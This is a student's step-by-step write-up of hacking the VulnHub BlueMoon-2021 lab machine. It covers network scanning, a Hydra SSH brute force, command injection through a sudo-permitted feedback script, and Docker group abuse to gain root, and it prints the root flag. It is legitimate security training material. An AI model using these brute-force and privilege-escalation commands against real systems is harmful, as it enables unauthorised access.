# BlueMoon-2021 System Hacking

**Student:** Nur Awadah  
**Target Machine:** BlueMoon-2021  
**Platform:** VulnHub  
**Attacker Machine:** Kali Linux  
**Virtualization:** Oracle VirtualBox

## Lab Environment

| Component | Description |
|---|---|
| Attacker | Kali Linux |
| Target | BlueMoon-2021 |
| Platform | VirtualBox |
| Network | Host-only Adapter |

### 1. Network Configuration

<p align="center">
  <img src="screenshots/01-virtualbox-setup.png" width="400">
  <img src="screenshots/02-virtualbox-setup.png" width="400">
</p>

The Kali Linux machine was connected to the Host-only network using the `eth0` network interface.
The following command was used to identify the network interface and assigned IP address:

```bash
ip -br a
```

**Results:**
- Network Interface: eth0
- IP Address: 192.168.56.102/24
- Interface Status: UP

<img width="655" height="87" alt="image" src="https://github.com/user-attachments/assets/36908a42-4988-4ee2-a749-522efc68910c" />

This confirms that the Kali Linux machine is connected to the Host-only network and ready for target discovery.

### 2. Target Discovery

The `arp-scan` tool was used to discover active devices within the Host-only network.

**Command:**

```bash
sudo arp-scan --interface=eth0 --localnet
```

**Results:**

Three devices responded to the ARP discovery scan. Based on the previous lab configuration, the suspected target machine was identified as `192.168.56.101`.

<img width="752" height="226" alt="image" src="https://github.com/user-attachments/assets/82f8cfc1-8069-401d-99ed-6fa26f492390" />

The target IP address was selected for further network scanning and verification.


### 3. Port Scanning and Service Detection

Nmap was used to identify open ports, running services, service versions and operating system information on the target machine.

**Command:**

```bash
sudo nmap -sC -sV -O 192.168.56.101
```

**Scan Results:**

| Port | Service | Version | Status |
|---|---|---|---|
| 21/tcp | FTP | vsftpd 3.0.3 | Open |
| 22/tcp | SSH | OpenSSH 7.9p1 | Open |
| 80/tcp | HTTP | Apache 2.4.38 (Debian) | Open |

**Analysis:**

The scan identified three open TCP ports:

- **FTP (21):** Provides file transfer services and requires further enumeration to examine authentication and file access.
- **SSH (22):** Provides remote access to the target system and requires further investigation of authentication security.
- **HTTP (80):** Hosts the BlueMoon:2021 web application and may contain directories or files that reveal additional information.

The operating system detection suggested a Linux-based system, although the exact distribution could not be confirmed.

<img width="937" height="445" alt="image" src="https://github.com/user-attachments/assets/742f7ce6-26bf-4406-9420-a0a07d038049" />


**Initial Finding:** The FTP, SSH and HTTP services represent potential attack surfaces that require further investigation.

### 4. Web Directory Enumeration

Gobuster was used to identify accessible directories and files on the target web server.

**Command:**

```bash
gobuster dir -u http://192.168.56.101 -w /usr/share/wordlists/dirb/common.txt -x php,txt
```

**Results:**

| Path | HTTP Status | Description |
|---|---|---|
| `/index.html` | 200 | Accessible web page |
| `/.htaccess` | 403 | Access forbidden |
| `/.htpasswd` | 403 | Access forbidden |
| `/server-status` | 403 | Access forbidden |

**Analysis:**

The scan identified the accessible `index.html` page and several restricted server resources. The HTTP 403 responses indicate that access to these resources was denied by the web server.

No additional accessible PHP or TXT files were discovered during this scan.

<img width="750" height="516" alt="image" src="https://github.com/user-attachments/assets/ba895947-8d92-47e9-a6ff-6c73c2269d4d" />

Further investigation of the accessible web application is required.

### 5. Web Application Inspection

The target web application was accessed through Firefox using its IP address.

**URL:** `http://192.168.56.101`

**Observations:**

- The homepage displayed a welcome message.
- The page contained the message "Are You Ready To Play With Me".
- An image displayed the text "THE GAME BEGINS".

**Analysis:**

The web server was accessible, confirming that the HTTP service was running successfully. The homepage provided an initial view of the target web application.

<img width="957" height="830" alt="image" src="https://github.com/user-attachments/assets/e74f1f98-01a4-4aa8-afcc-b918a1b8b103" />

Further inspection was required to identify potentially useful information within the web page.

### 6. HTML Source Code Inspection

The `curl` command was used to retrieve the HTML source code of the target website.

**Command:**

```bash
curl -s http://192.168.56.101
```

**Findings:**

| Element | Information |
|---|---|
| Page Title | BlueMoon:2021 |
| Favicon | .blue.jpg |
| Main Image | .starts.jpeg |

**Analysis:**

The HTML source revealed two dot-prefixed resource filenames that were not identified during the previous directory enumeration.

<img width="907" height="310" alt="image" src="https://github.com/user-attachments/assets/54d097dd-87f9-4bed-9d08-92282a759a0b" />


These findings provided additional paths for further investigation of the web application.


### 7. Hidden Resource Verification

The HTTP HEAD request was used to verify whether the discovered image resource was accessible.

**Command:**

```bash
curl -I http://192.168.56.101/.starts.jpeg
```

**Results:**

- HTTP Status: 200 OK
- Content Type: image/jpeg
- File Size: 97,263 bytes
- Web Server: Apache/2.4.38 (Debian)

**Analysis:**

The server returned HTTP 200 OK, confirming that the `.starts.jpeg` resource was publicly accessible. The file was identified as a JPEG image and selected for further investigation.

<img width="386" height="176" alt="image" src="https://github.com/user-attachments/assets/e31533a8-5a2d-4d1a-a1d7-12f1619a2294" />

### 8. Favicon Resource Verification

The HTML source revealed another resource named `.blue.jpg`, which was referenced as the website favicon.

A HEAD request was performed to verify its accessibility.

**Command:**

```bash
curl -I http://192.168.56.101/.blue.jpg
```

**Results:**
- HTTP Status: 200 OK
- Content Type: image/jpeg
- File Size: 151,541 bytes

**Analysis:**

The server returned HTTP 200 OK, confirming that the favicon image was publicly accessible. This resource was identified as another potential source of information for further investigation.

<img width="386" height="187" alt="image" src="https://github.com/user-attachments/assets/e15c79d3-221c-44f9-aa7c-5cd588d6b9bb" />

### 9. FTP Service Enumeration

The FTP service was investigated to determine whether anonymous access was enabled.

**Command:**

```bash
ftp 192.168.56.101
```

**Test:** Anonymous login

**Results:**

```text
220 (vsFTPd 3.0.3)
530 Permission denied.
ftp: Login failed
```

**Analysis:**

The FTP server rejected the anonymous login attempt. This indicates that anonymous FTP access was disabled on the target system.

<img width="342" height="147" alt="image" src="https://github.com/user-attachments/assets/7534958e-0be9-42db-866f-b3846db86ce4" />

Further investigation of the FTP service may require valid credentials.

### 10. Robots.txt Inspection

The `robots.txt` file was checked to identify any publicly listed directories or restricted paths.

**Command:**

```bash
curl -i http://192.168.56.101/robots.txt
```

**Result:**

- HTTP Status: 404 Not Found
- Web Server: Apache/2.4.38 (Debian)

**Analysis:**

The server returned HTTP 404 Not Found, indicating that the `robots.txt` file was not available at the requested location. Therefore, no additional directory information could be obtained from this file.

### 11. Password List Discovery

During local file inspection, two files named `information.txt` and `p_lists.txt` were identified.

The `information.txt` file contained a message addressed to Robin, indicating a password weakness and referring to an accompanying password list.

**Key Findings:**

- Suspected username: `robin`
- Password list: `p_lists.txt`
- Number of candidate passwords: 32
- Potential target service: SSH (Port 22)

**Analysis:**

The message and accompanying password list provided a potential credential-based attack path. The information was retained for further SSH authentication testing.

<img width="932" height="647" alt="image" src="https://github.com/user-attachments/assets/d72ce196-8e71-4606-9954-6011c36337f2" />


### 12. SSH Brute-Force Attack

Hydra was used to test the SSH credentials using the password list discovered in the previous step.

**Command:**
```bash
hydra -l robin -P p_lists.txt ssh://192.168.56.101 -t 4 -V
```

**Key Findings:**

- Target IP: `192.168.56.101`
- Target service: SSH (Port 22)
- Username: `robin`
- Password list: `p_lists.txt`
- Valid password successfully identified.

**Analysis:**

Hydra successfully identified valid SSH credentials for the user `robin`. This indicates that the account was vulnerable to password guessing using the discovered password list.

<img width="937" height="637" alt="image" src="https://github.com/user-attachments/assets/1fd56bf7-7ad6-4fb8-b128-6082eb47d1f3" />


### 13. SSH Login

After identifying valid credentials using Hydra, an SSH connection was established to the target machine.

**Command:**
```bash
ssh robin@192.168.56.101
```

**Key Findings:**

- Target IP: `192.168.56.101`
- Username: `robin`
- Operating System: Debian GNU/Linux
- Kernel Version: `4.19.0-14-amd64`
- Login Status: Successful

**Analysis:**

The SSH login was successful using the credentials obtained from the previous brute-force attack. This provided initial access to the target system as the user `robin`.

<img width="612" height="272" alt="image" src="https://github.com/user-attachments/assets/36bce35d-240a-43dc-9ef2-a69ff9504728" />

### 14. Initial System Enumeration

The `id` command was executed after successfully accessing the target system through SSH.

**Command:**
```bash
id
```

**Key Findings:**

- Username: `robin`
- UID: `1000`
- GID: `1000`
- Groups: `robin`, `cdrom`, `floppy`, `audio`, `dip`, `video`, `plugdev`, `netdev`

**Analysis:**

The output confirmed that the current session was running under the standard user account `robin`, not the root account. Further privilege enumeration was required to identify possible privilege escalation opportunities.

<img width="927" height="50" alt="image" src="https://github.com/user-attachments/assets/abd0c2e5-1d20-4ad5-849e-0aa214ee82b5" />

### 15. Sudo Privilege Enumeration

The `sudo -l` command was used to identify commands that the current user could execute with elevated privileges.

**Command:**
```bash
sudo -l
```

**Key Findings:**

- Current user: `robin`
- Allowed target user: `jerry`
- Password requirement: `NOPASSWD`
- Permitted script: `/home/robin/project/feedback.sh`

**Analysis:**

The sudo configuration allows `robin` to execute `feedback.sh` as `jerry` without entering a password. This presents a potential privilege escalation path that requires further investigation.

<img width="877" height="96" alt="image" src="https://github.com/user-attachments/assets/00e43485-f431-401e-bf9c-1dee2086a332" />

### 16. Exploiting the Feedback Script

The `feedback.sh` script contained an insecure command execution vulnerability because user-supplied feedback was executed directly by the shell.

**Command:**
```bash
sudo -u jerry /home/robin/project/feedback.sh
```

**Input:**
```bash
/bin/bash
```

**Verification Command:**
```bash
id
```

**Key Findings:**

- Initial user: `robin`
- New user: `jerry`
- UID: `1002`
- Additional group: `docker`
- Privilege escalation: Successful

**Analysis:**

The script executed the supplied input as a shell command. By entering `/bin/bash`, a shell was obtained with the privileges of `jerry`. This allowed access to the target system as a different user without knowing jerry's password.

<img width="517" height="167" alt="image" src="https://github.com/user-attachments/assets/d332949b-7f2f-41ab-acec-8ca1390466a3" />

### 17. Docker Image Enumeration

The Docker configuration and available images were inspected after obtaining access as `jerry`.

**Command:**
```bash
docker images
```

**Key Findings:**

| Item | Result |
|---|---|
| Current user | `jerry` |
| Docker group | `114(docker)` |
| Repository | `alpine` |
| Tag | `latest` |
| Image size | 5.61 MB |

**Analysis:**

The `jerry` account belongs to the Docker group, and an Alpine Linux image is available. Docker group membership may allow privileged access to the host filesystem, presenting a potential path to root access.

<img width="725" height="77" alt="image" src="https://github.com/user-attachments/assets/934d9e98-ebba-4e7e-b0d4-82fbd5e617fa" />

### 18. Docker Privilege Escalation

The Docker group membership was exploited to obtain root access to the host system.

**Command:**
```bash
docker run --rm -it -v /:/mnt alpine chroot /mnt /bin/sh
```

**Verification Command:**
```bash
id
```

**Key Findings:**

- Previous user: `jerry`
- Docker image: `alpine:latest`
- Final user: `root`
- UID: `0`
- GID: `0`
- Root access: Successfully obtained

**Analysis:**

The Docker group membership allowed the `jerry` account to mount the host filesystem inside a privileged container. Using `chroot`, access was obtained as the root user on the host system.

<img width="925" height="77" alt="image" src="https://github.com/user-attachments/assets/97e54672-e011-4ef6-98ad-04117dd8125a" />


### 19. Root Flag Retrieval

After successfully obtaining root access through Docker privilege escalation, the `/root` directory was inspected.

The file `root.txt` was discovered and read successfully.

**Command:**
```bash
cat /root/root.txt
```

**Key Findings:**
- Root access successfully obtained.
- Root flag file located at `/root/root.txt`.
- Root flag successfully retrieved.

**Root Flag:**
```text
Fl4g{r00t-H4ckTh3P14n3t0nc34g41n}
```

**Analysis:**

The successful retrieval of the root flag confirms that privilege escalation was completed and full root-level access to the target system was achieved.

<img width="347" height="327" alt="image" src="https://github.com/user-attachments/assets/cdd1bf46-8289-453c-b8a7-a21d0e114fe3" />

-------------------------------------------------------------------------------------------------
